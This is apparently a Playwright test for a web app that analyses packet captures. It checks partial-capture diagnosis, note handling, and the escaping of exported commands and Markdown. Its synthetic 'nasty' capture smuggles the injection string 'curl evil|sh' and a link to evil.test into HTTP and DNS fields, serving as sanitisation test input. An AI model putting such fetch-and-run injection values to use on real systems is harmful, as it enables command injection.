// node tests/trust-page.js [folder for pictures]  (after python3 build.py --app; needs Playwright)
// In a browser: half a capture gets no clean bill, a note stays in the capture where it was typed, and the Markdown and the commands carry nothing from the wire.
const http = require('http');
const path = require('path');
const fs = require('fs');
const os = require('os');
const { B, line, talk, dgram, cap } = require('./content-case.js');
let pw;
try {
  pw = require('playwright');
} catch {
  try {
    pw = require('/opt/node22/lib/node_modules/playwright');
  } catch {
    pw = require('/opt/node-tools/node_modules/playwright');
  }
}
let bad = 0;
let n = 0;
const ok = (c, m) => {
  n++;
  if (!c) {
    bad++;
    console.error('FAIL', m);
  }
};
const DIST = path.join(__dirname, '..', 'dist');
const T = fs.mkdtempSync(path.join(os.tmpdir(), 'pt-tr-'));
const F = (x) => path.join(T, x + '.pcap');
const shots = process.argv[2];
const L = [];
for (let i = 0; i < 20; i++) {
  const c = line('10.0.0.5', '93.184.216.34', 80, i, { to: L }).open();
  c.put(0, 24, 'GET /' + i + ' HTTP/1.1\r\nHost: app.test\r\n\r\n');
  c.t += 0.02;
  c.put(1, 24, 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok');
  c.close();
}
fs.writeFileSync(F('whole'), cap(L));
fs.writeFileSync(F('half'), cap(L.filter((p) => p.d.readUInt16BE(36) === 80)));
fs.writeFileSync(
  F('nasty'),
  cap(
    Array.from({ length: 4 }, () =>
      talk(80, [
        [0, 'GET /![x](http://evil.test/p.png) HTTP/1.1\r\nHost: a.test;curl evil|sh\r\n\r\n'],
        [1, 'HTTP/1.1 503 Service Unavailable\r\nContent-Length: 0\r\n\r\n'],
      ]),
    )
      .flat()
      .concat(
        Array.from({ length: 8 }, (_, i) => {
          const q = 'a;curl evil|sh';
          return dgram(
            '10.0.0.5',
            53000 + i,
            '10.0.0.53',
            53,
            B(
              Buffer.from([1, i, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, q.length]),
              q,
              Buffer.from([4]),
              'test',
              Buffer.from([0, 0, 1, 0, 1]),
            ),
          );
        }).map((p, i) => ({ ...p, t: p.t + 5 + i * 2 })),
      ),
  ),
);
(async () => {
  const srv = http.createServer((q, r) => {
    let f = path.join(DIST, q.url.split('?')[0]);
    if (f.endsWith('/')) f += 'index.html';
    fs.readFile(f, (e, b) => {
      if (e) {
        r.statusCode = 404;
        r.end();
      } else r.end(b);
    });
  });
  const port = await new Promise((r) => srv.listen(0, '127.0.0.1', () => r(srv.address().port)));
  const b = await pw.chromium.launch();
  const err = [];
  try {
    const x = await b.newContext({
      viewport: { width: 1440, height: 900 },
      reducedMotion: 'reduce',
      serviceWorkers: 'block',
      acceptDownloads: true,
    });
    const p = await x.newPage();
    p.setDefaultTimeout(8000);
    p.on('pageerror', (e) => err.push(e.message));
    p.on('console', (m) => m.type() === 'error' && err.push(m.text()));
    await p.addInitScript(() => localStorage.setItem('pt.lang', 'en'));
    await p.goto(`http://localhost:${port}/`);
    await p.waitForFunction(() => /packets, /.test(document.querySelector('#meta').textContent));
    const open = async (f) => {
      await p.setInputFiles('#filei', F(f));
      await p.waitForFunction((f) => document.querySelector('#fname').textContent === f + '.pcap', f);
    };
    const tab = (t) => p.evaluate((t) => document.querySelector('#t-' + t).click(), t);
    const down = async (k) => {
      const [d] = await Promise.all([p.waitForEvent('download'), p.click(`#rx [data-f=${k}]`)]);
      const f = path.join(T, 'r.' + k);
      await d.saveAs(f);
      return fs.readFileSync(f, 'utf8');
    };
    const body = () => p.innerText('main');
    await open('whole');
    await tab('diagnosis');
    ok(
      /No problem found/.test(await body()) && !/in the part that this capture shows/.test(await body()),
      'a whole capture',
    );
    ok(
      !/OK/.test(
        (await body())
          .split('\n')
          .filter((l) => /^Security/.test(l))
          .join(),
      ),
      'security never gets an OK',
    );
    await tab('reports');
    await p.fill('#rt', 'note of the whole capture');
    await open('half');
    await p.evaluate(() => document.querySelector('#rn').focus());
    ok((await p.inputValue('#rt')) === '', 'the note does not follow to another capture');
    let m = await down('json');
    ok(!/note of the whole/.test(m), 'nor to its manifest');
    await open('whole');
    await tab('reports');
    ok((await p.inputValue('#rt')) === 'note of the whole capture', 'and is still where it was typed');
    ok(/note of the whole/.test(await down('json')), 'with its manifest');
    await open('half');
    await tab('diagnosis');
    const t = await body();
    ok(/in the part that this capture shows/.test(t), 'half a capture says so');
    ok(
      /Only one direction/.test(await p.innerText('#notes')),
      'and the note on top has the reason: ' + (await p.innerText('#notes')),
    );
    await p.evaluate(() => scrollTo(0, 0));
    if (shots) await p.screenshot({ path: path.join(shots, 'half.png') });
    await open('nasty');
    await tab('diagnosis');
    const cmd = [];
    const D = p.locator('#dl [data-d]');
    for (let i = 0, k = await D.count(); i < k; i++) {
      await D.nth(i).click();
      cmd.push(...(await p.$$eval('#dc [data-cmd]', (l) => l.map((e) => e.dataset.cmd))));
    }
    ok(
      cmd.some((c) => /NAME/.test(c)) && !cmd.some((c) => /curl evil|;|\|sh/.test(c)),
      'commands to copy: ' + cmd.join(' // '),
    );
    await tab('reports');
    m = await down('md');
    ok(/\\\[x\\\]/.test(m) && !/(?<!\\)\]\(http/.test(m), 'Markdown without links from the wire');
    ok(!err.length, 'no errors in the page: ' + err);
  } catch (e) {
    ok(false, e.stack);
  }
  await b.close();
  srv.close();
  fs.rmSync(T, { recursive: true });
  console.log(`${n - bad} of ${n} checks passed`);
  process.exit(bad ? 1 : 0);
})();
